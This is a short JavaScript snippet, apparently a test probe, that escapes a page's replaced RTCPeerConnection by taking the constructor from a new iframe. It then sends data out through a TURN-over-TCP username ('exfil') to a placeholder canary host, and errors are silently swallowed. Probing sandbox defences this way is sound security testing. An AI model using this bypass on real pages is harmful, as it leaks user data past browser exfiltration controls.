// A new frame has its own, unreplaced RTCPeerConnection. TURN over TCP carries data in the username.
const f = document.createElement('iframe');
document.body.appendChild(f);
try {
  const pc = new f.contentWindow.RTCPeerConnection({iceServers: [
    {urls: 'turn:__CANARY_HOST__?transport=tcp', username: 'exfil', credential: 'x'}]});
  pc.createDataChannel('x'); pc.createOffer().then(o => pc.setLocalDescription(o)).catch(() => {});
} catch (e) {}
